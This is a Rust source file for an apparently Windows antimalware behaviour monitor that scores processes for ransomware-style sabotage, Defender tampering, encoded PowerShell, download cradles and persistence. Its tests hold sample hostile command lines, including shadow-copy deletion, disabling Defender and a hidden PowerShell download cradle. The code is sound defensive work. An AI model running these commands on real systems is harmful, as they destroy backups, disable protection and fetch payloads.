//! Behavior analysis: a light in-memory process tree and a risk score (0 to 100) per new
//! process. Pure code, no system calls: every rule is unit tested. Each rule that fires
//! adds points and records its evidence; the total is capped at 100.
//!
//! Guard rails against false positives:
//! - only script hosts and system tools are judged by their command line, so ordinary
//!   Windows processes (svchost, conhost...) score 0 whatever they run with;
//! - the parent rule needs an untrusted parent (browser, Office, PDF reader, Temp/Downloads);
//! - game launchers, anti-cheats and the Game Mode list are exempt, except for explicit
//!   system sabotage (shadow copy deletion...), which is never legitimate.
//!
//! Text patterns are matched on separate words, so this file never matches the YARA rules.

use aegide_ipc::BehaviorReason;
use std::collections::{HashMap, HashSet};
use std::time::{Duration, Instant};

/// Score from which a process is logged and its files deep-scanned.
pub const SUSPECT: u8 = 40;
/// Score from which a high priority alert is raised.
pub const CRITICAL: u8 = 70;

/// One process as seen by the monitor.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ProcNode {
    pub pid: u32,
    pub ppid: u32,
    /// Executable name, as in the process snapshot.
    pub name: String,
    /// Full image path; empty when the process could not be opened.
    pub path: String,
    pub cmdline: String,
    /// Creation time (FILETIME, 100 ns units): tells a real parent from a reused PID.
    pub started: u64,
}

/// Interpreters and system tools malware drives through their command line.
const SCRIPT_HOSTS: &[&str] = &[
    "powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe",
];
/// Children that are suspicious when an untrusted parent starts them.
const SHELLS: &[&str] = &["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe"];
/// Programs that open untrusted documents and pages.
const DOCUMENT_APPS: &[&str] = &[
    // browsers
    "chrome.exe", "msedge.exe", "firefox.exe", "opera.exe", "brave.exe", "vivaldi.exe", "iexplore.exe",
    // Office
    "winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "msaccess.exe", "mspub.exe", "onenote.exe", "visio.exe",
    // PDF readers
    "acrord32.exe", "acrobat.exe", "foxitreader.exe", "foxitpdfreader.exe", "sumatrapdf.exe",
];
/// Game launchers and anti-cheats: exempt (see the module docs).
const GAME_TOOLS: &[&str] = &[
    "steam.exe", "steamwebhelper.exe", "steamservice.exe", "epicgameslauncher.exe", "epicwebhelper.exe",
    "battle.net.exe", "agent.exe", "riotclientservices.exe", "riotclientux.exe", "vgc.exe", "vgtray.exe",
    "easyanticheat.exe", "easyanticheat_eos.exe", "beservice.exe", "faceit.exe", "faceitclient.exe",
    "eadesktop.exe", "eabackgroundservice.exe", "origin.exe", "upc.exe", "ubisoftconnect.exe",
    "galaxyclient.exe", "rockstarservice.exe", "launcher.exe", "gamingservices.exe", "xboxpcapp.exe",
];
/// Folder names games install under outside Program Files (`D:\SteamLibrary`, `C:\Riot Games`...).
const GAME_DIRS: &[&str] = &[
    "\\steamlibrary\\", "\\steamapps\\", "\\riot games\\", "\\epic games\\", "\\xboxgames\\", "\\gog games\\",
    "\\gog galaxy\\", "\\ubisoft\\", "\\ea games\\", "\\battle.net\\", "\\games\\",
];
const EXEC_EXTENSIONS: &[&str] =
    &[".exe", ".dll", ".scr", ".ps1", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".hta", ".bat", ".cmd"];

/// Machine facts the rules need, so they stay pure.
pub struct Env {
    /// Lower case, e.g. `c:\windows`.
    system_root: String,
    /// Lower case `Program Files` folders.
    program_files: Vec<String>,
    /// Lower case exempt executable names (game tools and the Game Mode list).
    exempt: HashSet<String>,
}

impl Env {
    pub fn new(system_root: &str, program_files: &[String], games: &[String]) -> Self {
        let mut exempt: HashSet<String> = GAME_TOOLS.iter().map(|s| s.to_string()).collect();
        exempt.extend(games.iter().map(|g| g.to_lowercase()));
        Self {
            system_root: system_root.trim_end_matches('\\').to_lowercase(),
            program_files: program_files.iter().map(|p| p.trim_end_matches('\\').to_lowercase()).collect(),
            exempt,
        }
    }

    /// From the environment of this machine.
    pub fn current(games: &[String]) -> Self {
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        let pf: Vec<String> = ["ProgramFiles", "ProgramFiles(x86)", "ProgramW6432"]
            .iter()
            .filter_map(|v| std::env::var(v).ok())
            .collect();
        Self::new(&root, &pf, games)
    }

    /// A file of the Windows folder (its Temp excepted). Any case.
    pub fn is_system(&self, path: &str) -> bool {
        let path = path.to_lowercase();
        under(&path, &self.system_root) && !under(&path, &format!("{}\\temp", self.system_root))
    }

    /// Installed under a Program Files folder (WindowsApps included). Any case.
    pub fn is_installed(&self, path: &str) -> bool {
        let path = path.to_lowercase();
        self.program_files.iter().any(|pf| under(&path, pf))
    }

    /// Game launcher, anti-cheat or game of the Game Mode list, run from where games are
    /// installed: Program Files, or a game library outside user profiles. A `steam.exe`
    /// in Downloads or %TEMP% is not exempt.
    // shortcut: any `\games\` folder outside C:\Users counts as a library (e.g. D:\Games);
    // tighten to known launcher roots if fake game names show up there.
    pub fn is_exempt(&self, p: &ProcNode) -> bool {
        let path = p.path.to_lowercase();
        let library = GAME_DIRS.iter().any(|d| path.contains(d)) && !path.contains("\\users\\");
        self.exempt.contains(&p.name.to_lowercase())
            && (self.is_installed(&path) || library)
            && !in_user_drop_zone(&path)
    }

    /// A Windows or installed-program binary that is not a script host.
    fn is_trusted_actor(&self, p: &ProcNode) -> bool {
        let path = p.path.to_lowercase();
        let installed = self.is_system(&path) || self.program_files.iter().any(|pf| under(&path, pf));
        installed && !SCRIPT_HOSTS.contains(&p.name.to_lowercase().as_str())
    }
}

fn under(path: &str, dir: &str) -> bool {
    path.len() > dir.len() && path.starts_with(dir) && path.as_bytes()[dir.len()] == b'\\'
}

fn in_user_drop_zone(path: &str) -> bool {
    let p = path.to_lowercase();
    p.contains("\\appdata\\local\\temp\\") || p.contains("\\downloads\\") || p.contains("\\windows\\temp\\")
}

/// Score of one process and the rules that fired.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct Assessment {
    pub score: u8,
    pub reasons: Vec<BehaviorReason>,
}

impl Assessment {
    fn add(&mut self, rule: &str, points: u8, evidence: impl Into<String>) {
        self.score = self.score.saturating_add(points).min(100);
        self.reasons.push(BehaviorReason { rule: rule.into(), points, evidence: evidence.into() });
    }
}

/// Lower case, quotes removed, runs of whitespace collapsed: `"A"  B` becomes `a b`.
fn normalize(cmdline: &str) -> String {
    cmdline.replace(['"', '\''], " ").split_whitespace().collect::<Vec<_>>().join(" ").to_lowercase()
}

/// Command line switches (`-x` / `/x`), without their prefix.
fn switches(norm: &str) -> impl Iterator<Item = &str> {
    norm.split(' ').filter_map(|t| t.strip_prefix('-').or_else(|| t.strip_prefix('/')))
}

/// `-e`, `-ec`, `-en` ... `-encodedcommand`: PowerShell accepts any prefix of the name.
fn is_encoded_switch(s: &str) -> bool {
    s == "ec" || (!s.is_empty() && "encodedcommand".starts_with(s) && (s == "e" || s.starts_with("en")))
}

fn has_window_hidden(norm: &str) -> bool {
    let words: Vec<&str> = norm.split(' ').collect();
    words.windows(2).any(|w| {
        let sw = w[0].trim_start_matches(['-', '/']);
        w[0] != sw && !sw.is_empty() && "windowstyle".starts_with(sw) && w[1] == "hidden"
    })
}

fn all(norm: &str, words: &[&str]) -> bool {
    words.iter().all(|w| norm.contains(w))
}

/// Explicit attempts to break recovery or turn protection off.
fn sabotage(norm: &str) -> Option<&'static str> {
    let shadow = ["shadows", "delete"];
    if all(norm, &["vssadmin"]) && all(norm, &shadow) && norm.contains(&format!("{} {}", shadow[1], shadow[0])) {
        return Some("vssadmin: shadow copy deletion");
    }
    if all(norm, &["shadowcopy", "delete"]) {
        return Some("wmic: shadow copy deletion");
    }
    if all(norm, &["wbadmin", "delete", "catalog"]) {
        return Some("wbadmin: backup catalog deletion");
    }
    if all(norm, &["bcdedit", "recoveryenabled"]) && norm.contains(&["recoveryenabled", "no"].join(" ")) {
        return Some("bcdedit: recovery disabled");
    }
    if all(norm, &["bcdedit", "bootstatuspolicy", "ignoreallfailures"]) {
        return Some("bcdedit: boot failures ignored");
    }
    // `$false` turns the protection back on.
    if (all(norm, &["mppreference", "-disable"]) && !norm.contains("$false")) || norm.contains("disableantispyware") {
        return Some("Microsoft Defender disabled");
    }
    if norm.contains("windefend") && (norm.contains("sc stop") || norm.contains("sc config") || norm.contains("sc.exe")) {
        return Some("Microsoft Defender service stopped");
    }
    None
}

/// Registers something to run again later.
fn persistence(norm: &str) -> bool {
    let task = norm.contains("schtasks") && switches(norm).any(|s| s == "create");
    let run_key = norm.contains("currentversion\\run")
        && (norm.contains("reg add") || norm.contains("reg.exe add") || norm.contains("itemproperty"));
    task || run_key || norm.contains("register-scheduledtask")
}

/// Scores `proc`. `parent` must be its real parent (same PPID, started before it).
pub fn assess(proc: &ProcNode, parent: Option<&ProcNode>, env: &Env) -> Assessment {
    let mut a = Assessment::default();
    let name = proc.name.to_lowercase();
    let norm = normalize(&proc.cmdline);

    if let Some(what) = sabotage(&norm) {
        a.add("system_sabotage", 60, what);
    }
    // Explicit sabotage is scored in full, exempt or not.
    let exempt = env.is_exempt(proc) || parent.is_some_and(|p| env.is_exempt(p));
    if exempt && a.reasons.is_empty() {
        return a;
    }

    if let Some(p) = parent {
        let pname = p.name.to_lowercase();
        let untrusted = DOCUMENT_APPS.contains(&pname.as_str()) || in_user_drop_zone(&p.path);
        // Browsers start native messaging hosts (password managers...) through cmd.exe.
        let native_host = norm.contains("chrome-extension://") || norm.contains("moz-extension://");
        if SHELLS.contains(&name.as_str()) && untrusted && !native_host {
            a.add("suspicious_parent", 40, format!("{} → {}", p.name, proc.name));
        }
    }

    if SCRIPT_HOSTS.contains(&name.as_str()) {
        let ps = name == "powershell.exe" || name == "pwsh.exe";
        if ps && let Some(s) = switches(&norm).find(|s| is_encoded_switch(s)) {
            a.add("encoded_command", 50, format!("-{s}"));
        }
        if ps && has_window_hidden(&norm) {
            a.add("hidden_window", 35, "-WindowStyle Hidden");
        }
        if let Some(m) = ["downloadstring", "downloadfile", "downloaddata"].iter().find(|m| norm.contains(**m)) {
            a.add("download_cradle", 40, *m);
        }
        if let Some(target) = temp_target(&norm) {
            a.add("temp_execution", 35, target);
        }
    }

    if persistence(&norm) {
        let actor = if matches!(name.as_str(), "schtasks.exe" | "reg.exe") { parent } else { Some(proc) };
        if !actor.is_some_and(|p| env.is_trusted_actor(p)) {
            let shown: String = proc.cmdline.chars().take(160).collect();
            a.add("persistence", 30, shown);
        }
    }
    a
}

/// A program or script under a temporary folder that the command line runs.
fn temp_target(norm: &str) -> Option<String> {
    for marker in ["\\appdata\\local\\temp\\", "\\windows\\temp\\", "%temp%\\", "$env:temp\\"] {
        if let Some(i) = norm.find(marker) {
            let rest = &norm[i..];
            if let Some(ext) = EXEC_EXTENSIONS.iter().find(|x| rest.contains(**x)) {
                let end = rest.find(*ext).map_or(rest.len(), |p| p + ext.len());
                return Some(rest[..end].to_string());
            }
        }
    }
    None
}

/// Existing-looking absolute file paths in a command line (scripts, payloads), at most 4.
pub fn cmdline_paths(cmdline: &str) -> Vec<String> {
    let mut out = Vec::new();
    for (i, chunk) in cmdline.split('"').enumerate() {
        for token in chunk.split(' ') {
            let t = token.trim_matches(['\'', ',', ';']);
            let b = t.as_bytes();
            let absolute = b.len() > 3 && b[0].is_ascii_alphabetic() && b[1] == b':' && b[2] == b'\\';
            if absolute && t.contains('.') && !out.iter().any(|o: &String| o.eq_ignore_ascii_case(t)) {
                out.push(t.to_string());
            }
        }
        // A quoted path may contain spaces.
        let c = chunk.trim();
        let b = c.as_bytes();
        if i % 2 == 1 && c.contains(' ') && b.len() > 3 && b[1] == b':' && b[2] == b'\\' && !out.iter().any(|o| o.eq_ignore_ascii_case(c)) {
            out.push(c.to_string());
        }
    }
    out.truncate(4);
    out
}

/// Processes currently running, plus recently exited ones (a dropper often exits right
/// after starting its child, and the chain must still be shown).
#[derive(Default)]
pub struct ProcessTree {
    nodes: HashMap<u32, ProcNode>,
    exited: HashMap<u32, (ProcNode, Instant)>,
}

/// How long an exited process stays available as a parent.
const KEEP_EXITED: Duration = Duration::from_secs(120);

impl ProcessTree {
    pub fn insert(&mut self, node: ProcNode) {
        self.exited.remove(&node.pid);
        self.nodes.insert(node.pid, node);
    }

    /// Moves processes that are no longer running to the exited list, and forgets old ones.
    pub fn retain_running(&mut self, running: &HashSet<u32>) {
        let gone: Vec<u32> = self.nodes.keys().filter(|p| !running.contains(p)).copied().collect();
        let now = Instant::now();
        for pid in gone {
            if let Some(n) = self.nodes.remove(&pid) {
                self.exited.insert(pid, (n, now));
            }
        }
        self.exited.retain(|_, (_, t)| t.elapsed() < KEEP_EXITED);
    }

    pub fn get(&self, pid: u32) -> Option<&ProcNode> {
        self.nodes.get(&pid).or_else(|| self.exited.get(&pid).map(|e| &e.0))
    }

    /// The real parent: same PID as `ppid` and started before the child (PIDs are reused).
    pub fn parent(&self, node: &ProcNode) -> Option<&ProcNode> {
        self.get(node.ppid).filter(|p| p.pid != node.pid && (p.started <= node.started || node.started == 0))
    }

    /// Executable names from the oldest known ancestor (at most 4 levels) down to `node`.
    pub fn chain(&self, node: &ProcNode) -> Vec<String> {
        let mut names = vec![node.name.clone()];
        let mut cur = node;
        while names.len() < 5
            && let Some(p) = self.parent(cur)
        {
            names.push(p.name.clone());
            cur = p;
        }
        names.reverse();
        names
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn env() -> Env {
        Env::new(r"C:\Windows", &[r"C:\Program Files".into(), r"C:\Program Files (x86)".into()], &["valorant.exe".into()])
    }

    fn node(pid: u32, ppid: u32, path: &str, cmdline: &str) -> ProcNode {
        let name = path.rsplit('\\').next().unwrap().to_string();
        ProcNode { pid, ppid, name, path: path.into(), cmdline: cmdline.into(), started: u64::from(pid) }
    }

    const PS: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
    const CMD: &str = r"C:\Windows\System32\cmd.exe";
    const WORD: &str = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE";
    const EXPLORER: &str = r"C:\Windows\explorer.exe";

    fn score(child: &ProcNode, parent: Option<&ProcNode>) -> Assessment {
        assess(child, parent, &env())
    }

    #[test]
    fn healthy_processes_score_zero() {
        let explorer = node(10, 1, EXPLORER, "C:\\Windows\\Explorer.EXE");
        for (path, cmd) in [
            (PS, r"powershell.exe -NoProfile -File C:\dev\build.ps1"),
            (CMD, r"cmd.exe /c npm run build"),
            (r"C:\Windows\System32\svchost.exe", r"C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule"),
            (r"C:\Windows\System32\vssadmin.exe", "vssadmin list shadows"),
            (r"C:\Program Files\Git\bin\git.exe", "git status"),
        ] {
            let a = score(&node(20, 10, path, cmd), Some(&explorer));
            assert_eq!(a.score, 0, "{cmd}: {:?}", a.reasons);
        }
        // Chrome native messaging host started through cmd.exe.
        let chrome = node(30, 10, r"C:\Program Files\Google\Chrome\Application\chrome.exe", "chrome.exe");
        let host = node(31, 30, CMD, r#"C:\Windows\system32\cmd.exe /d /c "C:\Program Files\PM\host.exe" chrome-extension://abc/"#);
        assert_eq!(score(&host, Some(&chrome)).score, 0);
        // A legitimate program registering a scheduled task.
        let updater = node(40, 10, r"C:\Program Files\Vendor\updater.exe", "updater.exe");
        let task = node(41, 40, r"C:\Windows\System32\schtasks.exe", r"schtasks /create /tn VendorUpdate /tr C:\x.exe /sc daily");
        assert_eq!(score(&task, Some(&updater)).score, 0);
    }

    #[test]
    fn suspicious_chains_score_40_or_more() {
        let word = node(10, 1, WORD, "WINWORD.EXE /n doc.docm");
        let a = score(&node(11, 10, CMD, "cmd.exe /c whoami"), Some(&word));
        assert_eq!(a.score, 40);
        assert_eq!(a.reasons[0].rule, "suspicious_parent");
        assert_eq!(a.reasons[0].evidence, "WINWORD.EXE → cmd.exe");

        let dropper = node(20, 1, r"C:\Users\bob\Downloads\invoice.exe", "invoice.exe");
        assert!(score(&node(21, 20, r"C:\Windows\System32\wscript.exe", "wscript.exe a.vbs"), Some(&dropper)).score >= SUSPECT);

        // Encoded PowerShell alone: 50.
        let a = score(&node(30, 1, PS, "powershell.exe -NoP -enc SQBFAFgA"), None);
        assert_eq!(a.score, 50);
        assert_eq!(a.reasons[0].rule, "encoded_command");
        assert_eq!(score(&node(31, 1, PS, "powershell -EncodedCommand SQBFAFgA"), None).score, 50);
        assert_eq!(score(&node(32, 1, PS, "powershell -ExecutionPolicy Bypass -File x.ps1"), None).score, 0);

        // Running a script from %TEMP%: 35, plus a hidden window: 70.
        let a = score(&node(33, 1, PS, r#"powershell -w hidden -File "C:\Users\bob\AppData\Local\Temp\a.ps1""#), None);
        assert_eq!(a.score, 70, "{:?}", a.reasons);

        // Unknown program creating a Run key: 30, not enough alone.
        let tool = node(40, 1, r"C:\Users\bob\AppData\Roaming\tool.exe", "tool.exe");
        let reg = node(41, 40, r"C:\Windows\System32\reg.exe", r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d y");
        let a = score(&reg, Some(&tool));
        assert_eq!((a.score, a.reasons[0].rule.as_str()), (30, "persistence"));
    }

    #[test]
    fn critical_scenarios_score_70_or_more() {
        // Office macro starting hidden encoded PowerShell that downloads a payload.
        let word = node(10, 1, WORD, "WINWORD.EXE");
        let cmd = "powershell.exe -w hidden -enc SQBFAFgA; (New-Object Net.WebClient).DownloadString('http://x')";
        let a = score(&node(11, 10, PS, cmd), Some(&word));
        assert_eq!(a.score, 100, "capped");
        assert!(a.reasons.len() >= 4);

        // Shadow copy deletion, even from System32 and even from an exempt parent.
        let vss = node(20, 1, r"C:\Windows\System32\vssadmin.exe", &format!("vssadmin.exe {} /all /quiet", ["Delete", "Shadows"].join(" ")));
        let steam = node(1, 0, r"C:\Program Files (x86)\Steam\steam.exe", "steam.exe");
        let from_steam = node(21, 1, vss.path.as_str(), &vss.cmdline);
        assert_eq!(score(&vss, None).score, 60);
        assert_eq!(score(&from_steam, Some(&steam)).score, 60);
        let a = score(&node(22, 10, CMD, &format!("cmd /c {}", vss.cmdline)), Some(&word));
        assert!(a.score >= CRITICAL, "{:?}", a.reasons);

        // Defender tampering from a script in Downloads.
        let mp = format!("powershell {} -DisableRealtimeMonitoring $true", ["Set", "MpPreference"].join("-"));
        let dropper = node(30, 1, r"C:\Users\bob\Downloads\setup.exe", "setup.exe");
        assert!(score(&node(31, 30, PS, &mp), Some(&dropper)).score >= CRITICAL);
        let bcd = format!("bcdedit /set {{default}} {}", ["recoveryenabled", "No"].join(" "));
        assert_eq!(score(&node(32, 1, r"C:\Windows\System32\bcdedit.exe", &bcd), None).score, 60);
    }

    #[test]
    fn game_tools_and_game_list_are_exempt() {
        let steam = node(10, 1, r"C:\Program Files (x86)\Steam\steam.exe", "steam.exe");
        let game = node(20, 1, r"D:\Riot Games\VALORANT\VALORANT.exe", "VALORANT.exe");
        let hidden_ps = "powershell -w hidden -enc SQBFAFgA";
        assert_eq!(score(&node(11, 10, PS, hidden_ps), Some(&steam)).score, 0);
        assert_eq!(score(&node(21, 20, PS, hidden_ps), Some(&game)).score, 0);
    }

    #[test]
    fn game_names_outside_install_folders_are_not_exempt() {
        let e = env();
        for p in [
            r"C:\Users\bob\AppData\Local\Temp\steam.exe",
            r"C:\Users\bob\Downloads\steam.exe",
            r"C:\Users\bob\Downloads\Games\valorant.exe",
            r"C:\Users\bob\Games\steam.exe",
            r"C:\Windows\Temp\steamapps\steam.exe",
        ] {
            assert!(!e.is_exempt(&node(1, 0, p, "")), "{p}");
        }
        assert!(e.is_exempt(&node(1, 0, r"D:\SteamLibrary\steamapps\common\x\valorant.exe", "")));
        let fake = node(10, 1, r"C:\Users\bob\Downloads\steam.exe", "steam.exe");
        assert!(score(&node(11, 10, PS, "powershell -w hidden -enc SQBFAFgA"), Some(&fake)).score >= SUSPECT);
    }

    #[test]
    fn tree_chain_and_pid_reuse() {
        let mut t = ProcessTree::default();
        t.insert(node(1, 0, EXPLORER, ""));
        t.insert(node(10, 1, WORD, ""));
        t.insert(node(11, 10, CMD, ""));
        t.insert(node(12, 11, PS, ""));
        assert_eq!(t.chain(t.get(12).unwrap()), ["explorer.exe", "WINWORD.EXE", "cmd.exe", "powershell.exe"]);

        // The parent exits: still known for the chain.
        t.retain_running(&[1, 11, 12].into_iter().collect());
        assert!(!t.nodes.contains_key(&10) && t.exited.contains_key(&10));
        assert_eq!(t.chain(t.get(12).unwrap()).len(), 4);

        // PID 5 reused by a process started after the child: not its parent.
        let mut late = node(5, 1, r"C:\x\late.exe", "");
        late.started = 1000;
        t.insert(late);
        let child = node(6, 5, CMD, "");
        assert!(t.parent(&child).is_none());
    }

    #[test]
    fn paths_in_command_lines() {
        let p = cmdline_paths(r#"powershell -File "C:\Users\John Doe\AppData\Local\Temp\a b.ps1" -x C:\tmp\y.vbs"#);
        assert_eq!(p, [r"C:\Users\John Doe\AppData\Local\Temp\a b.ps1", r"C:\tmp\y.vbs"]);
        assert!(cmdline_paths("cmd /c dir").is_empty());
    }
}
